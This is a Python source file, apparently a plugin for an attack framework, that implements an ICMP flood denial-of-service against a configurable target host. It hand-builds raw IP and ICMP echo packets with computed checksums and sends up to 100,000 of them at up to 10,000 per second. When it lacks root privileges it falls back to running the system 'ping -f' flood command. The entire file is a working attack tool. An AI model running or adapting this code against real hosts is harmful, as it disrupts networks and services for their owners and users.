#!/usr/bin/env python3
"""
ICMP Flood Attack Module
Sends ICMP echo requests to overwhelm the target
"""

import time
import random
import socket
import struct
from typing import Dict, Any
from .base_attack import BaseAttack

class ICMPFloodAttack(BaseAttack):
    """ICMP Flood Attack Implementation"""
    
    def __init__(self):
        super().__init__()
    
    def get_name(self) -> str:
        return "ICMP Flood Attack"
    
    def get_description(self) -> str:
        return "Sends ICMP echo requests to overwhelm the target with ping traffic"
    
    def get_parameters(self) -> Dict[str, Any]:
        return {
            'packet_count': {
                'type': 'int',
                'default': 10000,
                'min': 1000,
                'max': 100000,
                'description': 'Number of ICMP packets to send'
            },
            'packet_rate': {
                'type': 'int',
                'default': 1000,
                'min': 100,
                'max': 10000,
                'description': 'Packets per second'
            },
            'payload_size': {
                'type': 'int',
                'default': 56,
                'min': 0,
                'max': 1400,
                'description': 'Payload size in bytes'
            }
        }
    
    def _execute_attack(self) -> None:
        """Execute ICMP flood attack"""
        try:
            # Get parameters
            packet_count = self.params.get('packet_count', 10000)
            packet_rate = self.params.get('packet_rate', 1000)
            payload_size = self.params.get('payload_size', 56)

            # Calculate delay between packets
            delay = 1.0 / packet_rate if packet_rate > 0 else 0.001

            # Try raw socket first, fallback to system ping if not available
            attack_successful = False

            # Method 1: Raw socket (requires root)
            try:
                sock = socket.socket(socket.AF_INET, socket.SOCK_RAW, socket.IPPROTO_ICMP)
                sock.setsockopt(socket.IPPROTO_IP, socket.IP_HDRINCL, 1)
                print("🚀 Using raw socket for ICMP flood")

                try:
                    attack_successful = self._send_raw_packets(sock, packet_count, delay, payload_size)
                finally:
                    sock.close()

            except PermissionError:
                print("⚠️ Raw socket requires root privileges, trying alternative method...")
                # Method 2: System ping command (fallback)
                attack_successful = self._send_system_ping(packet_count, packet_rate)

            if not attack_successful:
                self._add_error("ICMP flood attack failed - no suitable method available")

        except Exception as e:
            self._add_error(f"ICMP flood execution error: {str(e)}")

    def _send_raw_packets(self, sock, packet_count: int, delay: float, payload_size: int) -> bool:
        """Send packets using raw socket"""
        try:
            for i in range(packet_count):
                if not self.is_running:
                    break

                try:
                    # Create ICMP packet
                    packet = self._create_icmp_packet(payload_size)

                    # Send packet
                    sock.sendto(packet, (self.target['host'], 0))

                    # Update statistics - packets sent successfully
                    self._update_stats(packets=1, bytes=len(packet), requests=1, successful_requests=1)

                except socket.error as e:
                    # Packet send failed
                    self._add_error(f"Packet send error: {str(e)}")
                    self._update_stats(packets=1, bytes=0, requests=1, successful_requests=0)

                # Add delay between packets
                if delay > 0:
                    time.sleep(delay)

                # Periodic progress update
                if i % 100 == 0 and i > 0:
                    print(f"🚀 ICMP Flood: Sent {i}/{packet_count} packets")

            return True

        except Exception as e:
            self._add_error(f"Raw packet sending error: {str(e)}")
            return False

    def _send_system_ping(self, packet_count: int, packet_rate: int) -> bool:
        """Send packets using system ping command (fallback)"""
        try:
            import subprocess

            # Calculate duration based on packet count and rate
            duration = max(1, packet_count // packet_rate)

            print(f"🚀 Using system ping for {duration} seconds")

            # Use ping command with flood option
            cmd = ['ping', '-f', '-s', '1400', self.target['host']]

            try:
                process = subprocess.Popen(cmd, stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)

                # Let it run for the calculated duration
                time.sleep(duration)

                # Try to terminate gracefully
                process.terminate()
                try:
                    process.wait(timeout=2)
                except subprocess.TimeoutExpired:
                    process.kill()

                # Estimate packets sent based on duration and rate
                estimated_packets = min(packet_count, duration * packet_rate)
                self._update_stats(packets=estimated_packets, bytes=estimated_packets * 1448, requests=estimated_packets, successful_requests=estimated_packets)

                return True

            except FileNotFoundError:
                self._add_error("System ping command not found")
                return False

        except Exception as e:
            self._add_error(f"System ping error: {str(e)}")
            return False
    
    def _create_icmp_packet(self, payload_size: int) -> bytes:
        """Create ICMP echo request packet"""
        # IP header
        ip_header = struct.pack('!BBHHHBBH4s4s',
            69,                     # Version and header length
            0,                      # Type of service
            28 + payload_size,      # Total length
            0,                      # Identification
            0,                      # Flags and fragment offset
            255,                    # Time to live
            1,                      # Protocol (ICMP)
            0,                      # Checksum
            socket.inet_aton(self._get_local_ip()),  # Source IP
            socket.inet_aton(self.target['host'])    # Destination IP
        )
        
        # ICMP header (Echo Request)
        icmp_type = 8  # Echo Request
        icmp_code = 0
        icmp_id = random.randint(1, 65535)
        icmp_seq = random.randint(1, 65535)
        
        icmp_header = struct.pack('!BBHHH',
            icmp_type,              # Type
            icmp_code,              # Code
            0,                      # Checksum
            icmp_id,                # Identifier
            icmp_seq                # Sequence number
        )
        
        # Payload
        payload = bytes(random.getrandbits(8) for _ in range(payload_size))
        
        # Calculate ICMP checksum
        icmp_data = icmp_header + payload
        icmp_checksum = self._calculate_checksum(icmp_data)
        
        # Rebuild ICMP header with checksum
        icmp_header = struct.pack('!BBHHH',
            icmp_type, icmp_code, icmp_checksum, icmp_id, icmp_seq
        )
        
        # Combine all parts
        packet = ip_header + icmp_header + payload
        
        # Calculate and set IP checksum
        ip_checksum = self._calculate_checksum(ip_header)
        packet = packet[:10] + struct.pack('!H', ip_checksum) + packet[12:]
        
        return packet
    
    def _calculate_checksum(self, data: bytes) -> int:
        """Calculate checksum"""
        if len(data) % 2 == 1:
            data += b'\x00'
        
        checksum = 0
        for i in range(0, len(data), 2):
            checksum += struct.unpack('!H', data[i:i+2])[0]
        
        checksum = (checksum >> 16) + (checksum & 0xffff)
        checksum += checksum >> 16
        return ~checksum & 0xffff
    
    def _get_local_ip(self) -> str:
        """Get local IP address"""
        try:
            s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
            s.connect(("8.8.8.8", 80))
            local_ip = s.getsockname()[0]
            s.close()
            return local_ip
        except Exception as e:
            print(f"Warning: Could not determine local IP: {e}")
            return "127.0.0.1"
